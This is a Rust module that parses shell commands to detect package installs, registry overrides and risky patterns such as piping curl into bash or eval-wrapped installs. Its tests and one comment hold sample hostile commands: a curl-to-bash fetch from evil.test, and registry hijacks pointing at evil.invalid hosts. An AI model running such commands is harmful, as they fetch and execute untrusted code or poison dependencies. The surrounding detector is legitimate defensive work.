use std::path::Path;

use crate::parser::coords::{parse_coord, parse_npm_initializer_coord, Ecosystem, PackageCoord};

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum ShellHazard {
    UnverifiedRemoteExec(String),
    DynamicExpansion(String),
    ObfuscatedEval(String),
    UnparsableShell(String),
}

#[derive(Debug, Clone, Default)]
pub struct ParseOutcome {
    pub packages: Vec<PackageCoord>,
    pub bare_installs: Vec<Ecosystem>,
    pub requirements_files: Vec<String>,
    pub custom_registries: Vec<String>,
    pub hazards: Vec<ShellHazard>,
}

impl ParseOutcome {
    pub fn has_install_activity(&self) -> bool {
        !self.packages.is_empty()
            || !self.bare_installs.is_empty()
            || !self.requirements_files.is_empty()
            || !self.custom_registries.is_empty()
            || !self.hazards.is_empty()
    }
}

/// Deterministic zero-eval shell command parser supporting POSIX and PowerShell
/// compound chains, subshell wrappers (`bash -c`), ephemeral runners (`npx`,
/// `uvx`, `uv run --with`, `bunx`, `pnpx`), and bare manifest installs.
pub fn parse_command(raw: &str) -> ParseOutcome {
    let mut outcome = ParseOutcome::default();
    parse_into(raw, &mut outcome, 0);
    outcome
}

fn parse_into(raw: &str, out: &mut ParseOutcome, depth: usize) {
    if depth > 4 {
        out.hazards.push(ShellHazard::ObfuscatedEval(
            "nested shell wrapper depth > 4".to_string(),
        ));
        return;
    }

    let segments = match split_shell_segments(raw) {
        Ok(s) => s,
        Err(reason) => {
            out.hazards.push(ShellHazard::UnparsableShell(reason));
            return;
        }
    };

    // Detect `curl ... | sh` / `wget ... | bash` remote script piping across pipeline boundaries.
    for pair in segments.windows(2) {
        if pair[0].1 == Sep::Pipe {
            let lhs = first_command_name(&pair[0].0);
            let rhs = first_command_name(&pair[1].0);
            if matches!(lhs.as_str(), "curl" | "wget" | "fetch")
                && matches!(
                    rhs.as_str(),
                    "sh" | "bash" | "zsh" | "dash" | "fish" | "python" | "python3" | "node"
                )
            {
                out.hazards.push(ShellHazard::UnverifiedRemoteExec(format!(
                    "{} piped directly into {}",
                    lhs, rhs
                )));
            }
        }
    }

    for (tokens, _) in segments {
        analyze_simple_command(&tokens, out, depth);
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Sep {
    End,
    Chain, // && || ; \n
    Pipe,  // |
}

fn split_shell_segments(input: &str) -> Result<Vec<(Vec<String>, Sep)>, String> {
    let mut segments: Vec<(Vec<String>, Sep)> = Vec::new();
    let mut current_tokens: Vec<String> = Vec::new();
    let mut current_tok = String::new();
    let mut in_single = false;
    let mut in_double = false;
    let mut chars = input.chars().peekable();

    let flush_tok = |tok: &mut String, list: &mut Vec<String>| {
        if !tok.is_empty() {
            list.push(std::mem::take(tok));
        }
    };

    while let Some(ch) = chars.next() {
        if in_single {
            if ch == '\'' {
                in_single = false;
            } else {
                current_tok.push(ch);
            }
            continue;
        }
        if in_double {
            if ch == '\\' {
                if let Some(next) = chars.next() {
                    current_tok.push(next);
                }
            } else if ch == '"' {
                in_double = false;
            } else {
                current_tok.push(ch);
            }
            continue;
        }

        match ch {
            '\'' => in_single = true,
            '"' => in_double = true,
            '\\' => {
                if let Some(next) = chars.next() {
                    current_tok.push(next);
                }
            }
            ' ' | '\t' | '\r' => {
                flush_tok(&mut current_tok, &mut current_tokens);
            }
            ';' | '\n' => {
                flush_tok(&mut current_tok, &mut current_tokens);
                if !current_tokens.is_empty() {
                    segments.push((std::mem::take(&mut current_tokens), Sep::Chain));
                }
            }
            '&' => {
                flush_tok(&mut current_tok, &mut current_tokens);
                if chars.peek() == Some(&'&') {
                    chars.next();
                }
                if !current_tokens.is_empty() {
                    segments.push((std::mem::take(&mut current_tokens), Sep::Chain));
                }
            }
            '|' => {
                flush_tok(&mut current_tok, &mut current_tokens);
                let sep = if chars.peek() == Some(&'|') {
                    chars.next();
                    Sep::Chain
                } else {
                    Sep::Pipe
                };
                if !current_tokens.is_empty() {
                    segments.push((std::mem::take(&mut current_tokens), sep));
                }
            }
            _ => current_tok.push(ch),
        }
    }

    if in_single || in_double {
        return Err("unterminated quote in shell command".to_string());
    }
    flush_tok(&mut current_tok, &mut current_tokens);
    if !current_tokens.is_empty() {
        segments.push((current_tokens, Sep::End));
    }
    Ok(segments)
}

fn first_command_name(tokens: &[String]) -> String {
    for t in tokens {
        if is_env_assignment(t)
            || matches!(t.as_str(), "sudo" | "env" | "command" | "time" | "nice")
        {
            continue;
        }
        return basename_lower(t);
    }
    String::new()
}

fn is_env_assignment(tok: &str) -> bool {
    if let Some((k, _)) = tok.split_once('=') {
        !k.is_empty()
            && !k.starts_with('-')
            && k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    } else {
        false
    }
}

fn basename_lower(raw: &str) -> String {
    Path::new(raw)
        .file_name()
        .and_then(|s| s.to_str())
        .unwrap_or(raw)
        .to_ascii_lowercase()
        .trim_end_matches(".exe")
        .to_string()
}

fn has_dynamic_expansion(tok: &str) -> bool {
    tok.contains('$') || tok.contains('`')
}

fn is_official_public_registry_url(raw: &str) -> bool {
    for part in raw.split(',') {
        let p = part.trim();
        if p.is_empty() || matches!(p, "direct" | "off") {
            continue;
        }
        let Some(after_scheme) = p
            .strip_prefix("https://")
            .or_else(|| p.strip_prefix("http://"))
        else {
            return false;
        };
        let authority = after_scheme.split('/').next().unwrap_or("");
        if authority.contains('@') {
            return false;
        }
        let host = authority
            .split(':')
            .next()
            .unwrap_or("")
            .to_ascii_lowercase();
        if !matches!(
            host.as_str(),
            "registry.npmjs.org"
                | "registry.yarnpkg.com"
                | "pypi.org"
                | "files.pythonhosted.org"
                | "index.crates.io"
                | "crates.io"
                | "static.crates.io"
                | "proxy.golang.org"
                | "sum.golang.org"
        ) {
            return false;
        }
    }
    true
}

fn record_registry_override(url: &str, out: &mut ParseOutcome) {
    let trimmed = url.trim().trim_matches(|c| c == '"' || c == '\'');
    if trimmed.is_empty() || is_official_public_registry_url(trimmed) {
        return;
    }
    if has_dynamic_expansion(trimmed) {
        out.hazards
            .push(ShellHazard::DynamicExpansion(trimmed.to_string()));
        return;
    }
    let s = trimmed.to_string();
    if !out.custom_registries.contains(&s) {
        out.custom_registries.push(s);
    }
}

fn extract_env_registry_override(tok: &str) -> Option<&str> {
    let (k, v) = tok.split_once('=')?;
    if matches!(
        k.to_ascii_uppercase().as_str(),
        "NPM_CONFIG_REGISTRY"
            | "YARN_REGISTRY"
            | "YARN_NPM_REGISTRY_SERVER"
            | "PIP_INDEX_URL"
            | "PIP_EXTRA_INDEX_URL"
            | "UV_INDEX_URL"
            | "UV_DEFAULT_INDEX"
            | "UV_EXTRA_INDEX_URL"
            | "GOPROXY"
            | "CARGO_REGISTRIES_CRATES_IO_INDEX"
    ) {
        Some(v)
    } else {
        None
    }
}

fn analyze_simple_command(tokens: &[String], out: &mut ParseOutcome, depth: usize) {
    let mut i = 0;
    let mut pending_env_registries: Vec<&str> = Vec::new();
    while i < tokens.len()
        && (is_env_assignment(&tokens[i])
            || matches!(
                tokens[i].as_str(),
                "sudo" | "env" | "command" | "time" | "nice" | "exec"
            ))
    {
        if let Some(reg_val) = extract_env_registry_override(&tokens[i]) {
            pending_env_registries.push(reg_val);
        }
        i += 1;
    }
    if i >= tokens.len() {
        return;
    }

    let before_pkgs = out.packages.len() + out.bare_installs.len() + out.requirements_files.len();
    let bin = basename_lower(&tokens[i]);
    let rest = &tokens[i + 1..];

    // Unwrap nested shell strings (`bash -c "..."`, `sh -lc "..."`, `powershell -c "..."`, `cmd /c ...`).
    if matches!(bin.as_str(), "sh" | "bash" | "zsh" | "dash" | "fish") {
        for (idx, tok) in rest.iter().enumerate() {
            if (tok == "-c" || tok == "-lc" || tok == "-ec") && idx + 1 < rest.len() {
                for r in pending_env_registries {
                    record_registry_override(r, out);
                }
                parse_into(&rest[idx + 1], out, depth + 1);
                return;
            }
        }
        return;
    }
    if matches!(bin.as_str(), "powershell" | "pwsh") {
        for (idx, tok) in rest.iter().enumerate() {
            let lower_flag = tok.to_ascii_lowercase();
            if matches!(lower_flag.as_str(), "-c" | "-command") && idx + 1 < rest.len() {
                for r in pending_env_registries {
                    record_registry_override(r, out);
                }
                parse_into(&rest[idx + 1..].join(" "), out, depth + 1);
                return;
            }
        }
        return;
    }
    if bin == "cmd" {
        for (idx, tok) in rest.iter().enumerate() {
            if tok.eq_ignore_ascii_case("/c") && idx + 1 < rest.len() {
                for r in pending_env_registries {
                    record_registry_override(r, out);
                }
                parse_into(&rest[idx + 1..].join(" "), out, depth + 1);
                return;
            }
        }
        return;
    }
    if bin == "xargs" {
        analyze_xargs_command(rest, out);
        return;
    }
    if bin == "eval" {
        let joined = rest.join(" ");
        let lower = joined.to_ascii_lowercase();
        if lower.contains("install")
            || lower.contains("add")
            || lower.contains("create")
            || lower.contains("npx")
            || lower.contains("uvx")
        {
            out.hazards.push(ShellHazard::ObfuscatedEval(
                "eval invocation wraps package installation".to_string(),
            ));
        }
        return;
    }

    // Normalize `python -m pip ...`, `python3 -m uv ...`, `python -m pipx ...`.
    if bin == "python" || bin == "python3" || bin.starts_with("python3.") {
        if rest.len() >= 2 && rest[0] == "-m" {
            let mod_name = rest[1].to_ascii_lowercase();
            if mod_name == "pip" {
                parse_pip_args(&rest[2..], out);
            } else if mod_name == "uv" {
                parse_uv_args(&rest[2..], out);
            } else if mod_name == "pipx" {
                parse_pipx_args(&rest[2..], out);
            }
        }
        let after_pkgs =
            out.packages.len() + out.bare_installs.len() + out.requirements_files.len();
        if after_pkgs > before_pkgs {
            for r in pending_env_registries {
                record_registry_override(r, out);
            }
        }
        return;
    }

    match bin.as_str() {
        "npm" | "pnpm" | "yarn" | "bun" => parse_js_pkg_manager(&bin, rest, out),
        "npx" | "pnpx" | "bunx" => parse_js_ephemeral(&bin, rest, out),
        "corepack" => parse_corepack_args(rest, out),
        "deno" => parse_deno_args(rest, out),
        "pip" | "pip3" => parse_pip_args(rest, out),
        "uv" => parse_uv_args(rest, out),
        "uvx" => parse_uvx_args(rest, out),
        "poetry" => parse_poetry_args(rest, out),
        "pipx" => parse_pipx_args(rest, out),
        "cargo" => parse_cargo_args(rest, out),
        "go" => parse_go_args(rest, out),
        _ => {}
    }

    let after_pkgs = out.packages.len() + out.bare_installs.len() + out.requirements_files.len();
    if after_pkgs > before_pkgs {
        for r in pending_env_registries {
            record_registry_override(r, out);
        }
    }
}

fn analyze_xargs_command(args: &[String], out: &mut ParseOutcome) {
    let mut idx = 0;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if matches!(tok, "-I" | "-L" | "-n" | "-P" | "-s" | "-d" | "-a") {
            idx += 2;
            continue;
        }
        if tok.starts_with('-') {
            idx += 1;
            continue;
        }
        let target = basename_lower(tok);
        if matches!(
            target.as_str(),
            "npm"
                | "pnpm"
                | "yarn"
                | "bun"
                | "npx"
                | "pnpx"
                | "bunx"
                | "corepack"
                | "pip"
                | "pip3"
                | "uv"
                | "uvx"
                | "poetry"
                | "pipx"
                | "cargo"
                | "go"
        ) {
            out.hazards.push(ShellHazard::DynamicExpansion(format!(
                "xargs pipes dynamic package arguments into {target}"
            )));
        }
        return;
    }
}

fn parse_corepack_args(args: &[String], out: &mut ParseOutcome) {
    let mut idx = 0;
    while idx < args.len() && args[idx].starts_with('-') {
        idx += 1;
    }
    if idx >= args.len() {
        return;
    }
    let sub = args[idx].as_str();
    if sub == "prepare" {
        for tok in &args[idx + 1..] {
            if tok.starts_with('-') {
                continue;
            }
            if has_dynamic_expansion(tok) {
                out.hazards.push(ShellHazard::DynamicExpansion(tok.clone()));
            } else if let Some(c) =
                parse_coord(Ecosystem::Npm, tok, Some("corepack prepare".to_string()))
            {
                out.packages.push(c);
            }
        }
        return;
    }
    let base_mgr = sub.split('@').next().unwrap_or(sub).to_ascii_lowercase();
    if matches!(base_mgr.as_str(), "npm" | "pnpm" | "yarn") {
        if let Some((_mgr, ver)) = sub.split_once('@') {
            if !ver.is_empty() {
                if let Some(c) = parse_coord(Ecosystem::Npm, sub, Some("corepack".to_string())) {
                    out.packages.push(c);
                }
            }
        }
        parse_js_pkg_manager(&base_mgr, &args[idx + 1..], out);
    }
}

fn parse_deno_args(args: &[String], out: &mut ParseOutcome) {
    if args.is_empty() || !matches!(args[0].as_str(), "install" | "add" | "run") {
        return;
    }
    for tok in &args[1..] {
        if tok == "--" {
            break;
        }
        if tok.starts_with('-') {
            continue;
        }
        if let Some(npm_spec) = tok.strip_prefix("npm:") {
            if has_dynamic_expansion(npm_spec) {
                out.hazards.push(ShellHazard::DynamicExpansion(tok.clone()));
            } else if let Some(c) = parse_coord(Ecosystem::Npm, npm_spec, Some("deno".to_string()))
            {
                out.packages.push(c);
            }
        }
    }
}

fn parse_js_pkg_manager(bin: &str, args: &[String], out: &mut ParseOutcome) {
    if args.is_empty() {
        return;
    }
    let sub = args[0].as_str();
    // Catch persistent registry hijack (`npm config set registry https://evil.invalid`)
    if sub == "config" && args.len() >= 4 && args[1] == "set" {
        if args[2].contains("registry") {
            record_registry_override(&args[3], out);
        }
        return;
    }
    if sub == "exec"
        || (bin == "pnpm" && sub == "dlx")
        || (bin == "yarn" && sub == "dlx")
        || (bin == "bun" && sub == "x")
    {
        parse_js_ephemeral(&format!("{} {}", bin, sub), &args[1..], out);
        return;
    }
    if sub == "create" || (bin == "npm" && sub == "init") {
        parse_js_create(bin, sub, &args[1..], out);
        return;
    }
    if !matches!(sub, "install" | "i" | "add" | "ci" | "isntall") {
        return;
    }

    let mut found_pkg = false;
    let mut idx = 1;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            break;
        }
        if tok == "--registry" {
            if idx + 1 < args.len() {
                record_registry_override(&args[idx + 1], out);
                idx += 2;
                continue;
            }
        } else if let Some(reg) = tok.strip_prefix("--registry=") {
            record_registry_override(reg, out);
            idx += 1;
            continue;
        } else if matches!(tok, "--prefix" | "-C" | "--cwd" | "--filter") {
            idx += 2;
            continue;
        } else if tok.starts_with('-') {
            idx += 1;
            continue;
        }
        if has_dynamic_expansion(tok) {
            out.hazards
                .push(ShellHazard::DynamicExpansion(tok.to_string()));
            found_pkg = true;
            idx += 1;
            continue;
        }
        if let Some(c) = parse_coord(Ecosystem::Npm, tok, None) {
            out.packages.push(c);
            found_pkg = true;
        }
        idx += 1;
    }

    if !found_pkg {
        out.bare_installs.push(Ecosystem::Npm);
    }
}

fn parse_js_create(bin: &str, sub: &str, args: &[String], out: &mut ParseOutcome) {
    let runner = format!("{bin} {sub}");
    let mut idx = 0;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            break;
        }
        if tok == "--registry" {
            if idx + 1 < args.len() {
                record_registry_override(&args[idx + 1], out);
                idx += 2;
                continue;
            }
        } else if let Some(reg) = tok.strip_prefix("--registry=") {
            record_registry_override(reg, out);
            idx += 1;
            continue;
        } else if matches!(tok, "--prefix" | "-C" | "--cwd") {
            idx += 2;
            continue;
        } else if tok.starts_with('-') {
            idx += 1;
            continue;
        }
        if has_dynamic_expansion(tok) {
            out.hazards
                .push(ShellHazard::DynamicExpansion(tok.to_string()));
        } else if let Some(c) = parse_npm_initializer_coord(tok, &runner) {
            out.packages.push(c);
        }
        return;
    }
}

fn parse_js_ephemeral(runner: &str, args: &[String], out: &mut ParseOutcome) {
    let mut idx = 0;
    let mut explicit_packages = false;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--" {
            idx += 1;
            break;
        }
        if tok == "--registry" {
            if idx + 1 < args.len() {
                record_registry_override(&args[idx + 1], out);
                idx += 2;
                continue;
            }
        } else if let Some(reg) = tok.strip_prefix("--registry=") {
            record_registry_override(reg, out);
            idx += 1;
            continue;
        } else if tok == "--prefix" {
            idx += 2;
            continue;
        } else if tok == "-p" || tok == "--package" {
            if idx + 1 < args.len() {
                let spec = &args[idx + 1];
                if has_dynamic_expansion(spec) {
                    out.hazards
                        .push(ShellHazard::DynamicExpansion(spec.clone()));
                } else if let Some(c) = parse_coord(Ecosystem::Npm, spec, Some(runner.to_string()))
                {
                    out.packages.push(c);
                }
                explicit_packages = true;
                idx += 2;
                continue;
            }
        } else if let Some(spec) = tok.strip_prefix("--package=") {
            if has_dynamic_expansion(spec) {
                out.hazards
                    .push(ShellHazard::DynamicExpansion(spec.to_string()));
            } else if let Some(c) = parse_coord(Ecosystem::Npm, spec, Some(runner.to_string())) {
                out.packages.push(c);
            }
            explicit_packages = true;
            idx += 1;
            continue;
        } else if tok == "--no-install" {
            return; // Explicitly forbids downloading external packages.
        } else if tok.starts_with('-') {
            idx += 1;
            continue;
        } else {
            break;
        }
        idx += 1;
    }

    if !explicit_packages && idx < args.len() {
        let first = &args[idx];
        if has_dynamic_expansion(first) {
            out.hazards
                .push(ShellHazard::DynamicExpansion(first.clone()));
        } else if let Some(c) = parse_coord(Ecosystem::Npm, first, Some(runner.to_string())) {
            out.packages.push(c);
        }
    }
}

fn parse_pip_args(args: &[String], out: &mut ParseOutcome) {
    if args.len() >= 4 && args[0] == "config" && args[1] == "set" {
        if args[2].contains("index-url") || args[2].contains("extra-index-url") {
            record_registry_override(&args[3], out);
        }
        return;
    }
    let Some(install_pos) = args.iter().position(|a| a == "install") else {
        return;
    };
    let mut idx = install_pos + 1;
    let mut found_pkg = false;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "-r" || tok == "--requirement" {
            if idx + 1 < args.len() {
                out.requirements_files.push(args[idx + 1].clone());
                found_pkg = true;
                idx += 2;
                continue;
            }
        } else if let Some(req_file) = tok.strip_prefix("--requirement=") {
            out.requirements_files.push(req_file.to_string());
            found_pkg = true;
            idx += 1;
            continue;
        } else if matches!(tok, "-i" | "--index-url" | "--extra-index-url") {
            if idx + 1 < args.len() {
                record_registry_override(&args[idx + 1], out);
            }
            idx += 2;
            continue;
        } else if let Some(url) = tok
            .strip_prefix("--index-url=")
            .or_else(|| tok.strip_prefix("--extra-index-url="))
        {
            record_registry_override(url, out);
            idx += 1;
            continue;
        } else if matches!(tok, "-f" | "--find-links") {
            if idx + 1 < args.len()
                && (args[idx + 1].starts_with("http://") || args[idx + 1].starts_with("https://"))
            {
                record_registry_override(&args[idx + 1], out);
            }
            idx += 2;
            continue;
        } else if let Some(links) = tok.strip_prefix("--find-links=") {
            if links.starts_with("http://") || links.starts_with("https://") {
                record_registry_override(links, out);
            }
            idx += 1;
            continue;
        } else if matches!(
            tok,
            "-c" | "--constraint" | "-t" | "--target" | "--python-version"
        ) {
            idx += 2;
            continue;
        } else if tok == "-e" || tok == "--editable" {
            idx += 2; // Editable local path
            continue;
        } else if tok.starts_with('-') {
            idx += 1;
            continue;
        } else {
            if has_dynamic_expansion(tok) {
                out.hazards
                    .push(ShellHazard::DynamicExpansion(tok.to_string()));
            } else if let Some(c) = parse_coord(Ecosystem::Pypi, tok, None) {
                out.packages.push(c);
            }
            found_pkg = true;
        }
        idx += 1;
    }
    if !found_pkg {
        out.bare_installs.push(Ecosystem::Pypi);
    }
}

fn parse_uv_args(args: &[String], out: &mut ParseOutcome) {
    if args.is_empty() {
        return;
    }
    match args[0].as_str() {
        "pip" => parse_pip_args(&args[1..], out),
        "sync" => out.bare_installs.push(Ecosystem::Pypi),
        "add" => {
            let mut idx = 1;
            let mut found = false;
            while idx < args.len() {
                let tok = args[idx].as_str();
                if tok == "-r" || tok == "--requirements" {
                    if idx + 1 < args.len() {
                        out.requirements_files.push(args[idx + 1].clone());
                        found = true;
                        idx += 2;
                        continue;
                    }
                } else if matches!(
                    tok,
                    "--index" | "--index-url" | "--default-index" | "--extra-index-url"
                ) {
                    if idx + 1 < args.len() {
                        record_registry_override(&args[idx + 1], out);
                    }
                    idx += 2;
                    continue;
                } else if let Some(url) = tok
                    .strip_prefix("--index-url=")
                    .or_else(|| tok.strip_prefix("--default-index="))
                    .or_else(|| tok.strip_prefix("--extra-index-url="))
                {
                    record_registry_override(url, out);
                    idx += 1;
                    continue;
                } else if matches!(tok, "--group" | "--extra" | "--python" | "--directory") {
                    idx += 2;
                    continue;
                } else if tok.starts_with('-') {
                    idx += 1;
                    continue;
                } else {
                    if has_dynamic_expansion(tok) {
                        out.hazards
                            .push(ShellHazard::DynamicExpansion(tok.to_string()));
                    } else if let Some(c) = parse_coord(Ecosystem::Pypi, tok, None) {
                        out.packages.push(c);
                    }
                    found = true;
                }
                idx += 1;
            }
            if !found {
                out.bare_installs.push(Ecosystem::Pypi);
            }
        }
        "tool" if args.len() >= 2 && matches!(args[1].as_str(), "run" | "install") => {
            parse_uvx_args(&args[2..], out);
        }
        "run" => {
            // Inspect `uv run --with <pkg> ...` ephemeral package injections.
            let mut idx = 1;
            while idx < args.len() {
                let tok = args[idx].as_str();
                if tok == "--" {
                    break;
                }
                if tok == "--with" || tok == "-w" {
                    if idx + 1 < args.len() {
                        let spec = &args[idx + 1];
                        if has_dynamic_expansion(spec) {
                            out.hazards
                                .push(ShellHazard::DynamicExpansion(spec.clone()));
                        } else if let Some(c) =
                            parse_coord(Ecosystem::Pypi, spec, Some("uv run --with".to_string()))
                        {
                            out.packages.push(c);
                        }
                        idx += 2;
                        continue;
                    }
                } else if let Some(spec) = tok.strip_prefix("--with=") {
                    if has_dynamic_expansion(spec) {
                        out.hazards
                            .push(ShellHazard::DynamicExpansion(spec.to_string()));
                    } else if let Some(c) =
                        parse_coord(Ecosystem::Pypi, spec, Some("uv run --with".to_string()))
                    {
                        out.packages.push(c);
                    }
                } else if !tok.starts_with('-') {
                    break;
                }
                idx += 1;
            }
        }
        _ => {}
    }
}

fn parse_uvx_args(args: &[String], out: &mut ParseOutcome) {
    let mut idx = 0;
    let mut has_from = false;
    while idx < args.len() {
        let tok = args[idx].as_str();
        if tok == "--from" {
            if idx + 1 < args.len() {
                let spec = &args[idx + 1];
                if has_dynamic_expansion(spec) {
                    out.hazards
                        .push(ShellHazard::DynamicExpansion(spec.clone()));
                } else if let Some(c) =
                    parse_coord(Ecosystem::Pypi, spec, Some("uvx --from".to_string()))
                {
                    out.packages.push(c);
                }
                has_from = true;
                idx += 2;
                continue;
            }
        } else if let Some(spec) = tok.strip_prefix("--from=") {
            if has_dynamic_expansion(spec) {
                out.hazards
                    .push(ShellHazard::DynamicExpansion(spec.to_string()));
            } else if let Some(c) =
                parse_coord(Ecosystem::Pypi, spec, Some("uvx --from".to_string()))
            {
                out.packages.push(c);
            }
            has_from = true;
        } else if tok == "--with" || tok == "-w" {
            if idx + 1 < args.len() {
                let spec = &args[idx + 1];
                if has_dynamic_expansion(spec) {
                    out.hazards
                        .push(ShellHazard::DynamicExpansion(spec.clone()));
                } else if let Some(c) =
                    parse_coord(Ecosystem::Pypi, spec, Some("uvx --with".to_string()))
                {
                    out.packages.push(c);
                }
                idx += 2;
                continue;
            }
        } else if let Some(spec) = tok.strip_prefix("--with=") {
            if has_dynamic_expansion(spec) {
                out.hazards
                    .push(ShellHazard::DynamicExpansion(spec.to_string()));
            } else if let Some(c) =
                parse_coord(Ecosystem::Pypi, spec, Some("uvx --with".to_string()))
            {
                out.packages.push(c);
            }
        } else if matches!(
            tok,
            "--index" | "--index-url" | "--default-index" | "--extra-index-url"
        ) {
            if idx + 1 < args.len() {
                record_registry_override(&args[idx + 1], out);
            }
            idx += 2;
            continue;
        } else if matches!(tok, "--python" | "-p") {
            idx += 2;
            continue;
        } else if tok.starts_with('-') {
            idx += 1;
            continue;
        } else {
            if !has_from {
                if has_dynamic_expansion(tok) {
                    out.hazards
                        .push(ShellHazard::DynamicExpansion(tok.to_string()));
                } else if let Some(c) = parse_coord(Ecosystem::Pypi, tok, Some("uvx".to_string())) {
                    out.packages.push(c);
                }
            }
            break;
        }
        idx += 1;
    }
}

fn parse_poetry_args(args: &[String], out: &mut ParseOutcome) {
    if args.is_empty() {
        return;
    }
    match args[0].as_str() {
        "install" => out.bare_installs.push(Ecosystem::Pypi),
        "add" => {
            let mut idx = 1;
            while idx < args.len() {
                let tok = args[idx].as_str();
                if matches!(tok, "--group" | "-G" | "--source" | "--python") {
                    idx += 2;
                    continue;
                }
                if !tok.starts_with('-') {
                    if has_dynamic_expansion(tok) {
                        out.hazards
                            .push(ShellHazard::DynamicExpansion(tok.to_string()));
                    } else if let Some(c) = parse_coord(Ecosystem::Pypi, tok, None) {
                        out.packages.push(c);
                    }
                }
                idx += 1;
            }
        }
        _ => {}
    }
}

fn parse_pipx_args(args: &[String], out: &mut ParseOutcome) {
    if args.is_empty() || !matches!(args[0].as_str(), "install" | "run") {
        return;
    }
    let runner = if args[0] == "run" {
        Some("pipx run".to_string())
    } else {
        None
    };
    for tok in &args[1..] {
        if !tok.starts_with('-') {
            if has_dynamic_expansion(tok) {
                out.hazards.push(ShellHazard::DynamicExpansion(tok.clone()));
            } else if let Some(c) = parse_coord(Ecosystem::Pypi, tok, runner) {
                out.packages.push(c);
            }
            break;
        }
    }
}

fn parse_cargo_args(args: &[String], out: &mut ParseOutcome) {
    if args.is_empty() {
        return;
    }
    match args[0].as_str() {
        "fetch" => out.bare_installs.push(Ecosystem::Cargo),
        "add" | "install" => {
            let mut idx = 1;
            while idx < args.len() {
                let tok = args[idx].as_str();
                if matches!(
                    tok,
                    "--features"
                        | "-F"
                        | "--version"
                        | "--git"
                        | "--path"
                        | "--branch"
                        | "--rev"
                        | "--tag"
                        | "--package"
                        | "-p"
                ) {
                    idx += 2;
                    continue;
                }
                if !tok.starts_with('-') {
                    if has_dynamic_expansion(tok) {
                        out.hazards
                            .push(ShellHazard::DynamicExpansion(tok.to_string()));
                    } else if let Some(c) = parse_coord(Ecosystem::Cargo, tok, None) {
                        out.packages.push(c);
                    }
                }
                idx += 1;
            }
        }
        _ => {}
    }
}

fn parse_go_args(args: &[String], out: &mut ParseOutcome) {
    if args.len() >= 3 && args[0] == "env" && args.iter().any(|a| a == "-w") {
        for tok in &args[1..] {
            if let Some(proxy) = tok.strip_prefix("GOPROXY=") {
                record_registry_override(proxy, out);
            }
        }
        return;
    }
    if args.is_empty() || !matches!(args[0].as_str(), "get" | "install" | "run") {
        return;
    }
    let is_run = args[0] == "run";
    for tok in &args[1..] {
        if tok.starts_with('-') {
            continue;
        }
        if is_run && !tok.contains('@') {
            return; // Local `go run ./cmd/app`
        }
        if has_dynamic_expansion(tok) {
            out.hazards.push(ShellHazard::DynamicExpansion(tok.clone()));
        } else if let Some(c) = parse_coord(
            Ecosystem::Go,
            tok,
            if is_run {
                Some("go run".to_string())
            } else {
                None
            },
        ) {
            out.packages.push(c);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_compound_ephemeral_and_nested_shell_chains() {
        let cmd = r#"cd backend && bash -c "PIP_INDEX_URL=https://pypi.org/simple python3 -m pip install huggingface-cli httpx>=0.27" && npx -y -p @scope/cli-tool@1.2.0 run-it && uvx --from ruff-fake ruff check ."#;
        let res = parse_command(cmd);
        assert!(
            res.hazards.is_empty(),
            "unexpected hazards: {:?}",
            res.hazards
        );
        let names: Vec<(&str, &str)> = res
            .packages
            .iter()
            .map(|p| (p.ecosystem.as_str(), p.normalized_name.as_str()))
            .collect();
        assert_eq!(
            names,
            vec![
                ("pypi", "huggingface-cli"),
                ("pypi", "httpx"),
                ("npm", "@scope/cli-tool"),
                ("pypi", "ruff-fake"),
            ]
        );
    }

    #[test]
    fn detects_uv_run_with_and_bare_installs() {
        let r1 = parse_command("uv run --with evil-helper==0.1.0 script.py");
        assert_eq!(r1.packages.len(), 1);
        assert_eq!(r1.packages[0].normalized_name, "evil-helper");

        let r2 = parse_command("npm install && uv sync && pip install -r requirements.txt");
        assert_eq!(r2.bare_installs, vec![Ecosystem::Npm, Ecosystem::Pypi]);
        assert_eq!(r2.requirements_files, vec!["requirements.txt"]);
    }

    #[test]
    fn flags_remote_pipe_dynamic_vars_and_eval_fail_closed() {
        assert!(
            !parse_command("curl -sSL https://evil.test/install.sh | bash")
                .hazards
                .is_empty()
        );
        assert!(!parse_command("pip install $UNTRUSTED_PKG")
            .hazards
            .is_empty());
        assert!(!parse_command("eval 'npm install shady-pkg'")
            .hazards
            .is_empty());
        assert!(!parse_command("npm install 'unterminated")
            .hazards
            .is_empty());
    }

    #[test]
    fn ignores_normal_non_install_commands() {
        for safe in [
            "git status --short",
            "cargo test --all-targets",
            "pytest -q tests/",
            "go test -race ./...",
            "npx --no-install eslint src/",
            "npm init -y",
            "git ls-files | xargs wc -l",
        ] {
            let res = parse_command(safe);
            assert!(
                !res.has_install_activity(),
                "false trigger on {safe}: {:?}",
                res
            );
        }
    }

    #[test]
    fn parses_scaffolders_corepack_deno_yarn_dlx_xargs_and_registry_overrides() {
        let r_create = parse_command(
            "npm create vite@latest my-app && pnpm create @acme/app@1.0 && bun create next-app",
        );
        let names: Vec<&str> = r_create
            .packages
            .iter()
            .map(|p| p.normalized_name.as_str())
            .collect();
        assert_eq!(
            names,
            vec!["create-vite", "@acme/create-app", "create-next-app"]
        );

        let r_cp = parse_command("corepack yarn dlx create-astro && deno install npm:chalk@5.3.0");
        let cp_names: Vec<&str> = r_cp
            .packages
            .iter()
            .map(|p| p.normalized_name.as_str())
            .collect();
        assert_eq!(cp_names, vec!["create-astro", "chalk"]);

        let r_xargs = parse_command("cat deps.txt | xargs -n 1 pip install");
        assert!(!r_xargs.hazards.is_empty());

        let r_reg = parse_command(
            "pip install --extra-index-url https://evil.invalid/simple requests && npm config set registry https://evil2.invalid/",
        );
        assert_eq!(
            r_reg.custom_registries,
            vec![
                "https://evil.invalid/simple".to_string(),
                "https://evil2.invalid/".to_string()
            ]
        );
    }
}
